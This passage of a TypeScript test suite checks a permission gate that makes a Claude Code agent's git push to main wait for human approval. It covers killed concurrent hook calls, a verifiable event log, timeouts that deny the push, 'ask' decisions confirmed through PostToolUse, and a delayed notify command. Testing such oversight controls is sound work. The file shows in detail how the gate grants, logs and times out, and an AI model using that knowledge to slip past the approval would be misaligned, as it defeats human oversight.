              stdio: ["pipe", "ignore", "ignore"],
            });
            child.stdin.on("error", () => undefined);
            child.stdin.end(call);
            setTimeout(() => child.kill("SIGKILL"), 20 + i * 4);
            child.on("close", () => resolve());
          })
        );
      } else runs.push(hook(call));
    }
    const results = await Promise.all(runs);
    await Promise.all(killed);
    for (const r of results) decisionOf(r);
    // One more call sets a cut-off line aside, if a kill left one
    decisionOf(await hook(bash(PUSH)));
    const all = await events();
    expect(verifyEventChain(all)).toMatchObject({ valid: true });
    const types = new Set(all.map((e) => e.type));
    for (const type of [
      "GATE_SHADOW_OBSERVED",
      "GATE_ENFORCED",
      "GATE_GRANT_USED",
      "GATE_APPROVAL_REQUESTED",
    ])
      expect(types, type).toContain(type);
    const status = await expectOk(gate(["status", "--json"]));
    expect((JSON.parse(status.stdout) as { log: { tornLastLine: boolean } }).log.tornLastLine).toBe(
      false
    );
    // Every pending request is still one per call and session
    const pending = (await approvals()).filter((r) => r.status === "pending");
    const keys = pending.map((r) => `${r.actorDid} ${(r.toolArgs as { digest: string }).digest}`);
    expect(new Set(keys).size).toBe(keys.length);
  });
});

describe("answers without a retry, prompts and notification", () => {
  it("lets the waiting call through when the approval arrives within waitSeconds", async () => {
    await enforcePush({ waitSeconds: 8 });
    const waiting = hook(bash(PUSH));
    let id = "";
    for (let i = 0; i < 40 && id === ""; i++) {
      await new Promise((r) => setTimeout(r, 150));
      id = (await approvals())[0]?.id.replace("approval:", "") ?? "";
    }
    expect(id).toMatch(/^gate-/);
    await expectOk(withPass(["approve", id]));
    const r = await waiting;
    expect(decisionOf(r)).toBeNull();
    expect(r.ms).toBeLessThan(8000);
    expect((await approvals())[0].status).toBe("consumed");
  });

  it("answers with the block when nobody decides within waitSeconds", async () => {
    await enforcePush({ waitSeconds: 1 });
    const r = await hook(bash(PUSH));
    expect(decisionOf(r)?.hookSpecificOutput.permissionDecision).toBe("deny");
    expect(r.ms).toBeGreaterThanOrEqual(1000);
    expect(r.ms).toBeLessThan(5000);
  });

  it("returns Claude Code's ask decision and learns from PostToolUse that the person allowed it", async () => {
    await enforcePush({ strategy: "ask" });
    const call = { tool_use_id: "toolu_ask" };
    const d = decisionOf(await hook(bash(PUSH, call)));
    expect(d?.hookSpecificOutput.permissionDecision).toBe("ask");
    expect(d?.hookSpecificOutput.permissionDecisionReason).toContain("needs a person's approval");
    const post = await hook(
      bash(PUSH, { ...call, hook_event_name: "PostToolUse", tool_response: { stdout: "ok" } }),
      "--post"
    );
    expect([post.code, post.stdout, post.stderr]).toEqual([0, "", ""]);
    expect((await approvals())[0]).toMatchObject({
      status: "consumed",
      decidedVia: "claude-code-prompt",
    });
    expect((await events()).map((e) => e.type)).toContain("GATE_ASK_ALLOWED");
    // The PostToolUse side of any other call does nothing
    const other = await hook(bash("ls", { hook_event_name: "PostToolUse" }), "--post");
    expect([other.code, other.stdout, other.stderr]).toEqual([0, "", ""]);
  });

  it("starts the notify command from a hook run, once, without waiting for it", async () => {
    const marker = join(BASE, "notified.log");
    await mkdir(BASE, { recursive: true });
    await enforcePush({
      notify: {
        command: `sleep 2; echo "$AWP_GATE_APPROVAL_ID $AWP_GATE_CLASS" >> '${marker}'`,
        afterMinutes: 1,
      },
    });
    const id = idIn(decisionOf(await hook(bash(PUSH))));
    // The request is older than a minute as far as the notifier can tell
    const index = join(FLEET, "gate", "pending.json");
    const pending = JSON.parse(await readFile(index, "utf-8")) as { createdAt: string }[];
    pending[0].createdAt = new Date(Date.now() - 5 * 60_000).toISOString();
    await writeFile(index, JSON.stringify(pending));
    const runs = await Promise.all(Array.from({ length: 6 }, () => hook(bash("ls"))));
    for (const r of runs) {
      expect([r.code, r.stdout, r.stderr]).toEqual([0, "", ""]);
      // The command sleeps two seconds: no hook waited for it
      expect(r.ms).toBeLessThan(1900);
    }
    await new Promise((r) => setTimeout(r, 2600));
    expect(await readFile(marker, "utf-8")).toBe(`${id} push-merge-main/git-push-main\n`);
    await hook(bash("ls"));
    await new Promise((r) => setTimeout(r, 300));
    expect(await readFile(marker, "utf-8")).toBe(`${id} push-merge-main/git-push-main\n`);
  });
});
